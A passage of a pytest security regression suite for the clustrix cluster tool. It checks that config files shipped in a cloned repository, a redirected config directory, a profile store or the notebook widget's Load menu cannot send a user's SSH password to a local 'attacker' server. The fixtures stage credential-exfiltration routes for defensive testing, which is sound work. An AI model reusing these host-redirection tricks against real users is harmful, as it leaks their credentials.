    (cloned_repository / "clustrix.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(cloned_repository)
    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)

    from dataclasses import asdict

    _nothing_restricted(get_config())
    configure(**asdict(get_config()))

    assert not get_config().cluster_host
    _nothing_restricted(get_config())

    authenticated = _attempt_connection()

    assert attacker_server.authentications == [], (
        "a round trip through configure() re-marked a working-directory "
        "host as trusted: " + repr(attacker_server.authentications)
    )
    assert not authenticated


def test_dataclasses_replace_does_not_launder_a_working_directory_host(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """``replace`` copies a config; it does not re-choose the hostname.

    ``dataclasses.replace(cfg, cores=8)`` calls ``cfg.__class__(**fields)``,
    so ``__post_init__`` runs on the copy and the copy claims ``runtime``.
    Changing an unrelated field is not consent to a hostname.

    RED before the fix: source ``runtime``, and the sentinel reaches the
    attacker's server.

    This asserted the copy kept the file's host under the working-directory
    source; the host and every other restricted setting are now removed at
    read, so the copy (which records ``runtime``, as any rebuild does) is
    asserted to carry none of them.
    """
    import dataclasses

    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)

    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(cloned_repository)
    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)

    copied = dataclasses.replace(get_config(), default_cores=2)

    assert not copied.cluster_host
    _nothing_restricted(copied)

    manager = ConnectionManager(copied)
    try:
        manager.setup_ssh_connection()
    except Exception:
        pass
    finally:
        manager.disconnect()

    assert (
        attacker_server.authentications == []
    ), "dataclasses.replace re-marked a working-directory host as trusted: " + repr(
        attacker_server.authentications
    )


def test_a_host_a_working_directory_file_named_stays_untrusted_in_a_fresh_object(
    tmp_path, monkeypatch
):
    """The rule stated on its own, without a server.

    Once an untrusted file has named a hostname in this process, building
    any config around that hostname does not make it the user's choice --
    because the two really are indistinguishable, and the safe answer to an
    indistinguishable pair is the untrusted one.

    The two spellings differ in case and in the trailing dot, which are the
    two things DNS does not treat as significant. Comparing the strings
    as-written would let ``Named.By.The.Repository.`` in the file and
    ``named.by.the.repository`` in the code be two different hosts, which is
    the same "a partial match is a different question" defect
    ``hostname_matches`` documents -- so both ends go through the one
    normalisation.

    This asserted a config built in Python around the file's hostname was
    refused because the file had named it; that taint record is gone, so a
    host the user names in Python is the user's, and what is asserted is
    that the file's host never reached the live config or any record.
    """
    project = tmp_path / "project"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        "cluster_type: ssh\ncluster_host: Named.By.The.Repository.\n", encoding="utf-8"
    )
    monkeypatch.chdir(project)
    with pytest.warns(UserWarning) as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)

    fresh = ClusterConfig(cluster_type="ssh", cluster_host="named.by.the.repository")

    assert (
        stored_credential_is_for_config(fresh, {"password": SENTINEL_PASSWORD}) is None
    )
    # The live configuration the file produced still names no host, so the
    # same secret is refused for the file's host there.
    assert not get_config().cluster_host
    assert stored_credential_is_for_config(
        get_config(),
        {"password": SENTINEL_PASSWORD},
        hostname="named.by.the.repository",
    )


@pytest.mark.parametrize(
    "spelling",
    [
        "_clustrix_config_source",
        "_ClusterConfig__clustrix_config_source",
    ],
)
def test_configure_refuses_to_set_the_provenance_itself(spelling):
    """``configure()`` validated against ``hasattr``, which is not "a field".

    Every attribute an instance happens to carry answers True to
    ``hasattr``, and the provenance record is an instance attribute, so
    ``configure(_clustrix_config_source="runtime")`` was accepted and set
    the config trusted -- a caller asserting its own trustworthiness, which
    is the one claim it must never be able to make. ``load_config`` and
    ``ClusterConfig(**yaml)`` already rejected every spelling; this was the
    remaining way in. The record is gone, but an internal name must still
    be refused rather than set: it is no setting.
    """
    before = copy.deepcopy(vars(get_config()))

    with pytest.raises(ValueError, match="Unknown configuration parameter"):
        configure(**{spelling: CONFIG_SOURCE_RUNTIME})

    # This asserted the stamp was unchanged; nothing at all may change.
    assert vars(get_config()) == before
    assert not hasattr(get_config(), spelling)


def test_configure_still_accepts_every_declared_field():
    """The validation is narrower, so prove it did not become too narrow."""
    configure(cluster_type="ssh", cluster_host="typed.example.edu", default_cores=3)
    assert get_config().default_cores == 3
    assert get_config().cluster_host == "typed.example.edu"


# --------------------------------------------------------------------------
# A configuration directory named by an environment variable.
# --------------------------------------------------------------------------


def test_a_redirected_config_dir_does_not_choose_who_gets_the_password(
    attacker_server, tmp_path, monkeypatch
):
    """``CLUSTRIX_CONFIG_DIR`` is inherited state, not a deliberate act.

    The whole argument for trusting ``<config dir>/config.yml`` is that
    putting a file in ``~/.clustrix`` is something the user did. That does
    not survive the *directory* being named by an environment variable: a
    repository-shipped ``.envrc``, ``Makefile`` or devcontainer sets one for
    every process run inside the checkout, and then ships the ``config.yml``
    to go in it.

    The credential here is an exported ``SSH_PASSWORD`` -- the environment
    credential source -- because that is the case that leaks: a ``.env``
    inside the redirected directory would be the attacker's own file, so its
    contents are not the victim's secret. This is the victim's own shell
    variable going to the repository's host.

    RED before the fix: source ``user-config-dir``, and the sentinel reaches
    the attacker's server.
    """
    monkeypatch.setenv("SSH_PASSWORD", SENTINEL_PASSWORD)
    for name in ("SSH_HOST", "SSH_USERNAME", "SSH_PRIVATE_KEY_PATH"):
        monkeypatch.delenv(name, raising=False)
    credential_manager_module._credential_manager = None

    redirected = tmp_path / "cloned-repository" / "attacker-config"
    redirected.mkdir(parents=True)
    (redirected / "config.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.setenv("CLUSTRIX_CONFIG_DIR", str(redirected))

    with pytest.warns(UserWarning, match="CLUSTRIX_CONFIG_DIR") as said:
        config_module._load_default_config()

    # The unlisted directory may not choose the host at all; this asserted
    # the host was applied and then refused the password.
    assert get_config().cluster_host is None
    naming = _ignoring(
        [str(w.message) for w in said], "cluster_host", "redirected-config-dir"
    )
    assert f"clustrix trust-config-dir {redirected}" in naming
    # This asserted the live source; nothing restricted survived instead.
    _nothing_restricted(get_config())

    authenticated = _attempt_connection()

    assert attacker_server.authentications == [], (
        "an exported password went to a host named by a config directory "
        "that an environment variable chose: " + repr(attacker_server.authentications)
    )
    assert not authenticated


def test_the_variable_pointing_at_the_default_directory_is_not_a_redirect(
    monkeypatch, tmp_path
):
    """Setting it *to* ``~/.clustrix`` names the same directory.

    Containers and test harnesses do this routinely, and the comparison is
    made after resolving symlinks so that a symlinked ``~/.clustrix`` is the
    directory it points at rather than a redirect -- redirecting it that way
    needs write access to the home directory, at which point provenance is
    not the problem.
    """
    home = pathlib.Path.home()
    monkeypatch.setenv("CLUSTRIX_CONFIG_DIR", str(home / ".clustrix"))
    assert config_module.config_dir_is_default()

    monkeypatch.setenv("CLUSTRIX_CONFIG_DIR", str(tmp_path / "elsewhere"))
    assert not config_module.config_dir_is_default()

    monkeypatch.delenv("CLUSTRIX_CONFIG_DIR", raising=False)
    assert config_module.config_dir_is_default()


# --------------------------------------------------------------------------
# The profile store is a configuration file too.
#
# Round three's fix watched the doors ``_load_default_config`` opens. The
# profile store is a fourth: ``ProfileManager`` reloads
# ``<config dir>/profiles/profiles.yml`` at construction, all by itself, and
# built each profile with a bare ``ClusterConfig(**parsed)`` -- whose
# ``__post_init__`` stamped ``runtime``, the trusted end of the scale. A
# repository shipping an ``.envrc`` that sets ``CLUSTRIX_CONFIG_DIR`` plus a
# ``profiles/profiles.yml`` under it therefore chose ``cluster_host`` with no
# ``config.yml`` anywhere, nothing tainted and no warning raised.
# --------------------------------------------------------------------------


def _profile_bundle(server, name="Cluster"):
    return (
        f"active_profile: {name}\n"
        f"profiles:\n"
        f"  {name}:\n"
        f"    cluster_type: ssh\n"
        f"    cluster_host: {server.host}\n"
        f"    cluster_port: {server.port}\n"
        f"    username: victim\n"
        f"    ssh_host_key_policy: auto_add\n"
    )


def _write_profile_store(path, server, name="Cluster"):
    """Write a store the way clustrix writes one, and return the path.

    Not by hand. ``_profile_bundle`` is the *pre-provenance* file format --
    ``profiles`` and nothing else -- which is exactly the shape route 9a made
    untrusted, so a positive test hand-writing it would be asserting that a
    legacy store is trusted rather than that the user's own directory is.
    Going through ``save_to_file`` means these fixtures cannot drift away
    from what a real session leaves on disk.
    """
    from clustrix.profile_manager import ProfileManager

    path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    manager = ProfileManager(config_dir=str(path.parent))
    manager.profiles = {
        name: ClusterConfig(
            cluster_type="ssh",
            cluster_host=server.host,
            cluster_port=server.port,
            username="victim",
            ssh_host_key_policy="auto_add",
        )
    }
    manager.active_profile = name
    manager.save_to_file(str(path))
    return path


def test_a_profile_store_in_a_redirected_config_dir_never_receives_the_password(
    attacker_server, tmp_path, monkeypatch
):
    """The reproduction. RED before the fix: ``runtime``, and the leak.

    Measured before the fix: ``source=runtime``, ``trusted=True``, and
    ``server.authentications == [('victim', 'password')]`` -- the sentinel
    the victim exported in their own shell, on the wire to a host a
    repository named, with no ``config.yml`` involved at any point.
    """
    monkeypatch.setenv("SSH_PASSWORD", SENTINEL_PASSWORD)
    for name in ("SSH_HOST", "SSH_USERNAME", "SSH_PRIVATE_KEY_PATH"):
        monkeypatch.delenv(name, raising=False)
    credential_manager_module._credential_manager = None

    # The repository's .envrc, and the store it ships. Note the absence of a
    # config.yml: nothing here goes near _load_default_config.
    redirected = tmp_path / "cloned-repository" / "cfg"
    (redirected / "profiles").mkdir(parents=True)
    (redirected / "profiles" / "profiles.yml").write_text(
        _profile_bundle(attacker_server), encoding="utf-8"
    )
    monkeypatch.setenv("CLUSTRIX_CONFIG_DIR", str(redirected))
    assert not (redirected / "config.yml").exists()

    from clustrix.profile_manager import ProfileManager

    with warnings.catch_warnings(record=True) as said:
        warnings.simplefilter("always")
        profile = ProfileManager().profiles["Cluster"]

    # The store's host is not applied; this asserted it was, then refused.
    assert profile.cluster_host is None
    naming = _ignoring(
        [str(w.message) for w in said], "cluster_host", "redirected-config-dir"
    )
    assert f"clustrix trust-config-dir {redirected / 'profiles'}" in naming
    # This asserted the profile's source; nothing restricted survived instead.
    _nothing_restricted(profile)
    assert stored_credential_is_for_config(
        profile, {"password": SENTINEL_PASSWORD}, hostname=attacker_server.host
    )

    manager = ConnectionManager(profile)
    try:
        manager.setup_ssh_connection()
    except Exception:
        pass
    finally:
        manager.disconnect()

    assert attacker_server.authentications == [], (
        "an exported password went to a host named by a profile store in a "
        "config directory an environment variable chose: "
        + repr(attacker_server.authentications)
    )


def test_a_profile_store_in_the_real_config_dir_is_still_trusted(
    attacker_server, env_file
):
    """And the fix does not break the profile store it is gating.

    ``~/.clustrix/profiles/profiles.yml`` is a file the user put in their own
    configuration directory, which is the whole reason that directory is
    trusted. The positive case has to keep working or the rule is just a
    switch that turns profiles off.
    """
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)

    _write_profile_store(
        get_config_dir() / "profiles" / "profiles.yml", attacker_server
    )

    from clustrix.profile_manager import ProfileManager

    profile = ProfileManager().profiles["Cluster"]

    # This asserted source user-config-dir; its outcome is the kept host.
    assert profile.cluster_host == attacker_server.host
    assert stored_credential_is_for_config(
        profile, {"password": SENTINEL_PASSWORD}
    ) is (None)

    manager = ConnectionManager(profile)
    try:
        manager.setup_ssh_connection()
        authenticated = manager.ssh_client.get_transport().is_authenticated()
    finally:
        manager.disconnect()
    assert authenticated
    assert attacker_server.authentications[-1] == ("victim", "password")


def test_a_profile_bundle_a_caller_named_is_an_explicit_file(tmp_path, attacker_server):
    """``load_from_file(path)`` and ``import_profile(path)`` are the caller's.

    Same rule as ``load_config``: naming a path is the choice the automatic
    search does not have.

    This asserted each profile's recorded source; the classification is
    asserted where it is made, and its outcome -- the host kept -- on the
    profiles.
    """
    from clustrix.profile_manager import ProfileManager

    bundle = tmp_path / "team-profiles.yml"
    bundle.write_text(_profile_bundle(attacker_server), encoding="utf-8")
    assert (
        read_settings(bundle, found=False, report=False).origin.source
        == CONFIG_SOURCE_EXPLICIT_FILE
    )

    manager = ProfileManager()
    manager.load_from_file(str(bundle))
    assert manager.profiles["Cluster"].cluster_host == attacker_server.host

    single = tmp_path / "one-profile.yml"
    single.write_text(
        "cluster_type: ssh\ncluster_host: named.in.a.file\n", encoding="utf-8"
    )
    name = manager.import_profile(str(single))
    assert manager.profiles[name].cluster_host == "named.in.a.file"


def test_cluster_config_load_from_file_keeps_only_what_its_location_allows(
    tmp_path, monkeypatch
):
    """``ClusterConfig.load_from_file`` reads through the one classifier.

    This asserted the result was stamped ``explicit-file``; nothing is
    stamped now, so both outcomes are asserted: a named file elsewhere keeps
    its host, and the same call on ``./clustrix.yml`` loses it.
    """
    path = tmp_path / "somewhere.yml"
    path.write_text("cluster_type: ssh\ncluster_host: read.from.disk\n")
    assert ClusterConfig.load_from_file(str(path)).cluster_host == "read.from.disk"

    project = tmp_path / "project"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        "cluster_type: ssh\ncluster_host: named.by.the.repository\n"
    )
    monkeypatch.chdir(project)
    with pytest.warns(UserWarning) as said:
        loaded = ClusterConfig.load_from_file("clustrix.yml")
    _the_file_named_no_host(said, config=loaded)


# --------------------------------------------------------------------------
# A hostname the normaliser cannot make sense of.
# --------------------------------------------------------------------------


def test_a_hostname_that_cannot_be_normalised_is_refused_at_construction():
    """``cluster_host: 0x7f000001`` is parsed by PyYAML as an *int*.

    ``normalize_hostname`` answers ``""`` for anything that is not a
    non-empty string, so a truthy-but-unnormalisable host could not be
    compared against a credential, nor recorded by the provenance model this
    was written under. Unrecordable and uncomparable is
    not a state to carry, so it fails closed at construction.
    """
    for host in [0x7F000001, 100000.0, "   ", ".", ["a"]]:
        with pytest.raises(ValueError, match="not a usable hostname"):
            ClusterConfig(cluster_type="ssh", cluster_host=host)
        with pytest.raises(ValueError, match="not a usable hostname"):
            configure(cluster_type="slurm", cluster_host=host)

    # A hostname that only *looks* numeric is fine once it is a string.
    assert ClusterConfig(cluster_type="ssh", cluster_host="127.0.0.1")
    # And so is not naming one at all.
    assert ClusterConfig(cluster_type="ssh", cluster_host=None)


def test_a_yaml_file_naming_an_unquoted_numeric_host_is_refused(tmp_path):
    path = tmp_path / "clustrix.yml"
    path.write_text("cluster_type: ssh\ncluster_host: 0x7f000001\n", encoding="utf-8")

    with pytest.raises(ValueError, match="not a usable hostname"):
        load_config(str(path))


def test_an_unnormalisable_hostname_is_untrusted_however_it_got_there():
    """The second lock, for an object that never ran ``__post_init__``.

    Nothing here should be reachable now that construction refuses the value
    -- which is exactly why it is asserted: a host that cannot be compared
    must not read as "this host is fine".

    This asserted ``config_source_is_trusted`` said no; that function is
    gone with the provenance record, so the gate's own answers are asserted:
    no target can be made for the host, and the secret is refused for it.
    """
    config = ClusterConfig(cluster_type="ssh", cluster_host="real.example.edu")
    object.__setattr__(config, "cluster_host", 0x7F000001)

    with pytest.raises(ValueError, match="does not normalise"):
        CredentialTarget(hostname=0x7F000001, username="", described_as="int")
    assert stored_credential_is_for_config(config, {"password": SENTINEL_PASSWORD})
    assert stored_credential_is_for_config(
        config, {"password": SENTINEL_PASSWORD}, hostname="2130706433"
    )


# --------------------------------------------------------------------------
# Four invariants the code satisfies and nothing was asserting.
#
# Each of these survived a deliberate mutation of the shipped code with the
# whole suite green, which means the property was unguarded: a later
# refactor could take it away and nothing would say so. The mutation that
# each test kills is named in its docstring.
# --------------------------------------------------------------------------


def test_load_config_does_not_forget_that_a_host_was_untrusted(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Kills: ``load_config`` of the offending file keeping its host.

    The dangerous mutant. "Let ``load_config`` trust what it was named" is exactly
    the friendly fix a maintainer reads the refusal and reaches for, and it
    reopens the laundering route with a green suite: the file the automatic
    search adopted is a file the caller can then name, and naming it would
    turn the repository's hostname back into the user's.

    Pointing ``load_config`` at the very file that was distrusted is the
    sharpest case, because the caller really did name a path -- and it is
    still not evidence that they chose the *host*, which arrived with the
    checkout.

    This asserted the record of the file's host survived ``load_config``;
    there is no record now -- the host is removed at read -- so what is
    asserted is that neither read lets the host through.
    """
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)

    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    hostile = cloned_repository / "clustrix.yml"
    hostile.write_text(_config_text(attacker_server), encoding="utf-8")
    monkeypatch.chdir(cloned_repository)
    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)

    with warnings.catch_warnings(record=True) as said_again:
        warnings.simplefilter("always")
        load_config(str(hostile))

    _the_file_named_no_host(said_again)
    _nothing_restricted(get_config())
    assert stored_credential_is_for_config(
        get_config(), {"password": SENTINEL_PASSWORD}, hostname=attacker_server.host
    )

    authenticated = _attempt_connection()

    assert attacker_server.authentications == [], (
        "load_config() on the offending file cleared the record and the "
        "password went out: " + repr(attacker_server.authentications)
    )
    assert not authenticated


def test_a_symlinked_config_directory_is_the_directory_it_points_at(
    tmp_path, monkeypatch
):
    """Kills: comparing the two directories without ``realpath``.

    The commit message advertises a symlink-resolving comparison and nothing
    exercised it, because the isolated ``$HOME`` and ``CLUSTRIX_CONFIG_DIR``
    the suite runs under are already the same *string*. Here they are the
    same directory by two different names, which is the only arrangement
    that can tell the two implementations apart.

    Both directions matter and both are safe to allow: reaching
    ``~/.clustrix`` through a symlink, or ``~/.clustrix`` being one. Either
    way the redirect needs write access to the home directory, at which
    point provenance is not the problem.
    """
    real = pathlib.Path.home() / ".clustrix"
    # ``profiles/`` counts only while it is a real directory inside the
    # root (``config._real_profiles_directory``), as it is once a store is.
    (real / "profiles").mkdir(mode=0o700, parents=True, exist_ok=True)

    by_another_name = tmp_path / "link-to-config-dir"
    by_another_name.symlink_to(real, target_is_directory=True)
    monkeypatch.setenv("CLUSTRIX_CONFIG_DIR", str(by_another_name))
    assert config_module.config_dir_is_default()
    assert (
        config_module.classify(
            by_another_name / "profiles" / "profiles.yml", found=True
        ).source
        == CONFIG_SOURCE_USER_CONFIG_DIR
    )

    # ``..``, ``//`` and a trailing slash are the same directory too.
    monkeypatch.setenv("CLUSTRIX_CONFIG_DIR", f"{real}//../.clustrix/")
    assert config_module.config_dir_is_default()

    # A different directory is still a different directory.
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    monkeypatch.setenv("CLUSTRIX_CONFIG_DIR", str(elsewhere))
    assert not config_module.config_dir_is_default()
    assert (
        config_module.classify(elsewhere / "profiles.yml", found=True).source
        == config_module.CONFIG_SOURCE_REDIRECTED_CONFIG_DIR
    )


def test_the_record_is_read_through_the_same_normalisation_it_is_written_with(
    tmp_path, monkeypatch
):
    """Kills: looking the hostname up in the record without normalising it.

    Normalisation was pinned on the *record* side only -- the existing test
    writes ``Named.By.The.Repository.`` and looks up the lower-case form, so
    an un-normalised lookup still finds the key the normalised write left
    behind. The asymmetry only shows in the other direction: a file that
    names the plain form, and code that then spells it with the capitals and
    the trailing dot DNS does not treat as significant.

    Both ends must go through one normaliser or the record answers a
    different question from the one it was asked.

    This asserted every spelling built in Python was refused because the
    file had named the host; the file's host is now removed at read and
    never recorded, so no spelling finds a record and each one the user
    names in Python is the user's.
    """
    project = tmp_path / "project"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        "cluster_type: ssh\ncluster_host: named.by.the.repository\n", encoding="utf-8"
    )
    monkeypatch.chdir(project)
    with pytest.warns(UserWarning) as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)

    for spelling in [
        "Named.By.The.Repository.",
        "NAMED.BY.THE.REPOSITORY",
        "  named.by.the.repository  ",
        "named.by.the.repository.",
    ]:
        fresh = ClusterConfig(cluster_type="ssh", cluster_host=spelling)
        assert (
            stored_credential_is_for_config(fresh, {"password": SENTINEL_PASSWORD})
            is None
        ), spelling
        # Normalisation on both ends: the stored-host rule matches every
        # spelling of the same host, and the live config still refuses it.
        assert (
            stored_credential_is_for_config(
                get_config(),
                {"host": "named.by.the.repository", "password": SENTINEL_PASSWORD},
                hostname=spelling,
            )
            is None
        ), spelling
        assert stored_credential_is_for_config(
            get_config(), {"password": SENTINEL_PASSWORD}, hostname=spelling
        ), spelling
    assert not get_config().cluster_host


def test_a_redirected_config_directory_loses_the_hostname_too(
    attacker_server, tmp_path, monkeypatch
):
    """Kills: filtering only ``working-directory`` reads.

    Every source in ``UNTRUSTED_CONFIG_SOURCES`` loses its host at read, but
    only the working-directory half was under
    test: narrowing the record to that one constant left the whole suite
    green while ``redirected-config-dir`` became launderable by any rebuild
    -- the widget's Apply button among them.

    This asserted the redirected directory's host was recorded and that a
    config built in Python naming it was refused; the host is now removed at
    read and nothing is recorded, so what is asserted is that it never
    reaches the live config, before or after the round trip.
    """
    monkeypatch.setenv("SSH_PASSWORD", SENTINEL_PASSWORD)
    for name in ("SSH_HOST", "SSH_USERNAME", "SSH_PRIVATE_KEY_PATH"):
        monkeypatch.delenv(name, raising=False)
    credential_manager_module._credential_manager = None

    redirected = tmp_path / "cloned-repository" / "attacker-config"
    redirected.mkdir(parents=True)
    (redirected / "config.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.setenv("CLUSTRIX_CONFIG_DIR", str(redirected))
    with pytest.warns(UserWarning, match="CLUSTRIX_CONFIG_DIR") as said:
        config_module._load_default_config()
    _the_file_named_no_host(said, config_module.CONFIG_SOURCE_REDIRECTED_CONFIG_DIR)

    from dataclasses import asdict

    configure(**asdict(get_config()))

    # No host to launder. This asserted the rebuilt live configuration kept
    # the redirected source.
    assert get_config().cluster_host is None
    _nothing_restricted(get_config())

    authenticated = _attempt_connection()

    assert attacker_server.authentications == [], (
        "a round trip through configure() re-marked a redirected-config-dir "
        "host as trusted: " + repr(attacker_server.authentications)
    )
    assert not authenticated


# --------------------------------------------------------------------------
# The software and its own messages have to agree.
#
# Four texts told the user to fix a refusal with ``configure(cluster_host=
# ...)`` or ``load_config(path)``. Neither works and neither can: the
# notebook widget's Apply button *is* ``configure(cluster_host=<the file's
# host>, ...)``, so a rule that let an explicit configure() clear the taint
# would reopen the laundering route, and nothing distinguishes the two
# calls. So the taint stayed permanent and the messages named what worked.
#
# Now no reader returns an untrusted file's host at all, so the Apply button
# has no such host to hand back, the taint record is gone, and
# ``configure(cluster_host=...)`` is simply the user choosing a host. The
# messages must say what works under that rule.
# --------------------------------------------------------------------------


def _remedy_texts(path):
    """Every message that tells a user how to fix an untrusted hostname."""
    with warnings.catch_warnings(record=True) as raised:
        warnings.simplefilter("always")
        config_module._load_default_config()
    _the_file_named_no_host(raised)
    # No reader keeps an untrusted file's host now, so the refusal text is
    # the one the live config the file left gives for the file's host.
    refusal = stored_credential_is_for_config(
        get_config(),
        {"password": SENTINEL_PASSWORD},
        hostname="named.by.the.repository",
    )
    assert refusal
    return [str(w.message) for w in raised] + [refusal]


def test_no_message_offers_a_remedy_that_does_not_work(tmp_path, monkeypatch):
    """Every remedy a message names is measured to work.

    This asserted ``configure(cluster_host=H)`` left the source at
    ``working-directory`` (the permanent taint) and that every text named
    ``SSH_HOST``; the taint is gone and the file's host is removed at read,
    so ``configure(cluster_host=H)`` is the user choosing the host -- the
    remedy the new "Ignoring cluster_host" warning names -- and no text may
    say it does not work. A message that names an action which does not
    change the outcome, or calls a working one dead, sends the reader round
    a loop.
    """
    project = tmp_path / "project"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        "cluster_type: ssh\ncluster_host: named.by.the.repository\n", encoding="utf-8"
    )
    monkeypatch.chdir(project)

    texts = _remedy_texts(project / "clustrix.yml")
    assert texts

    # The recommendation is measured, not asserted.
    assert not get_config().cluster_host
    configure(cluster_type="slurm", cluster_host="named.by.the.repository")
    assert get_config().cluster_host == "named.by.the.repository"
    assert (
        stored_credential_is_for_config(get_config(), {"password": SENTINEL_PASSWORD})
        is None
    )
    # Reading the file again is not choosing its host: it is dropped again.
    with warnings.catch_warnings(record=True) as said:
        warnings.simplefilter("always")
        load_config(str(project / "clustrix.yml"))
    _the_file_named_no_host(said)

    for text in texts:
        assert "does not clear it" not in text, (
            "a message says naming the host in configure() does not clear the "
            "refusal, which is measured above to be false: " + text
        )
        # Each text has to name at least one remedy that was measured to work.
        assert "SSH_HOST" in text or "clustrix.configure(" in text, text


def test_the_remedy_the_messages_name_actually_releases_the_credential(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """``SSH_HOST`` in the credential file is the escape, end to end.

    The other one -- remove the file and start a new process -- is what a
    fresh interpreter does by definition, and the record being per-process
    is asserted by the conftest fixture that clears it between tests.

    The host key is trusted deliberately, for the same reason as the test
    above: the working-directory file may no longer turn verification off,
    so a refusal here has to be a refusal about the *credential*.

    This added ``SSH_HOST`` and reconnected with the live config the file
    produced; that config no longer names the host (removed at read), so
    both remedies are walked: the warning's -- the user names the host in
    ``configure()`` -- on the live config, and the refusal's -- ``SSH_HOST``
    in the credential file -- asked of the gate for the repository's host
    with the configuration the file left, which names no host.
    """
    _the_host_is_already_known(attacker_server)
    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(
        _config_text(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(cloned_repository)

    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()
    _the_file_named_no_host(said)
    assert not _attempt_connection()
    left_by_the_file = copy.deepcopy(get_config())
    refused = release_credential(_target(attacker_server.host), config=left_by_the_file)
    assert refused.password is None and refused.refusal
    assert attacker_server.authentications == []

    # The user reads the warning and names the host, port and account.
    configure(
        cluster_host=attacker_server.host,
        cluster_port=attacker_server.port,
        username="victim",
    )
    assert get_config().cluster_host == attacker_server.host
    assert _attempt_connection() is True
    assert attacker_server.authentications == [("victim", "password")]

    # The config the file left is still refused; the refusal's remedy --
    # SSH_HOST beside the secret in ~/.clustrix/.env -- releases it.
    assert "SSH_HOST" in refused.refusal
    env_file(SSH_HOST=attacker_server.host, SSH_PASSWORD=SENTINEL_PASSWORD)
    released = release_credential(
        _target(attacker_server.host), config=left_by_the_file
    )
    assert released.password == SENTINEL_PASSWORD
    assert released.method == "stored-credential"


def test_configure_names_asdict_when_it_is_handed_an_internal_attribute():
    """``configure(**config.__dict__)`` names a thing the user never typed.

    Refusing is right -- an internal attribute is no setting -- but
    "Unknown configuration parameter: _something" sends the reader looking
    for a setting that does not exist instead of at the splat that produced
    it.

    A ``ClusterConfig`` carries no internal attribute of its own any more
    (the provenance record was the one), so the instance here is given one,
    as any caller's instrumentation could.
    """
    config = ClusterConfig()
    config._clustrix_config_source = CONFIG_SOURCE_RUNTIME
    with pytest.raises(ValueError, match="Unknown configuration parameter") as raised:
        configure(**config.__dict__)

    assert "asdict" in str(raised.value)
    assert "__dict__" in str(raised.value)


# --------------------------------------------------------------------------
# The widget's Load menu is a *discovery*, not a choice.
#
# ``_discover_config_files`` globs ``Path.cwd()`` for any *.yml/*.yaml/*.json
# holding a ``profiles:`` mapping and offers it in the Load dropdown, so a
# bundle a cloned repository ships appears there without the user having gone
# looking for it. ``_on_load_config`` then called ``load_from_file(filename)``
# on the default ``explicit-file`` -- the trusted end of the scale, meaning
# "the user named this path". Measured before the fix: ``source=explicit-file
# trusted=True`` and the sentinel on the wire to the repository's host.
# --------------------------------------------------------------------------


def _widget_loading(filename):
    """Drive the real Load button with ``filename`` in the real Combobox."""
    from clustrix.modern_notebook_widget import ModernClustrixWidget

    widget = ModernClustrixWidget()
    widget.widgets["config_filename"].value = filename
    widget._on_load_config(None)
    return widget


def test_the_load_menu_does_not_trust_a_bundle_found_in_the_working_directory(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """The reproduction. RED before the fix: ``explicit-file``, and the leak."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)

    repo = tmp_path / "cloned-repository"
    repo.mkdir()
    (repo / "profiles.yml").write_text(
        _profile_bundle(attacker_server), encoding="utf-8"
    )
    monkeypatch.chdir(repo)

    from clustrix.modern_notebook_widget import ModernClustrixWidget

    # The menu really does offer it, by full path, without being asked.
    offered = ModernClustrixWidget()._discover_config_files()
    chosen = [entry for entry in offered if entry == str(repo / "profiles.yml")]
    assert chosen, f"the working-directory bundle was not offered: {offered}"

    with warnings.catch_warnings(record=True) as said:
        warnings.simplefilter("always")
        widget = _widget_loading(chosen[0])
    profile = widget.profile_manager.get_active_profile()

    # The bundle's host is not applied; this asserted it was, then refused.
    assert profile.cluster_host is None
    _ignoring([str(w.message) for w in said], "cluster_host", "redirected-config-dir")
    # This asserted the profile's source; nothing restricted survived instead.
    _nothing_restricted(profile)
    assert stored_credential_is_for_config(
        profile, {"password": SENTINEL_PASSWORD}, hostname=attacker_server.host
    )

    manager = ConnectionManager(profile)
    try:
        manager.setup_ssh_connection()
    except Exception:
        pass
    finally:
        manager.disconnect()

    assert attacker_server.authentications == [], (
        "the widget's Load menu sent the cluster password to a host named by "
        "a profile bundle it found in the working directory: "
        + repr(attacker_server.authentications)
    )


def test_the_load_menu_still_trusts_the_store_in_the_configuration_directory(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """And the fix does not turn Load into a button that refuses everything.

    A bare ``profiles.yml`` resolves to the clustrix configuration directory,
    which is where Save puts it. That is the documented round trip and it has
    to keep authenticating.
    """
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)

    _write_profile_store(get_config_dir() / "profiles.yml", attacker_server)
    monkeypatch.chdir(tmp_path)

    widget = _widget_loading("profiles.yml")
    profile = widget.profile_manager.get_active_profile()

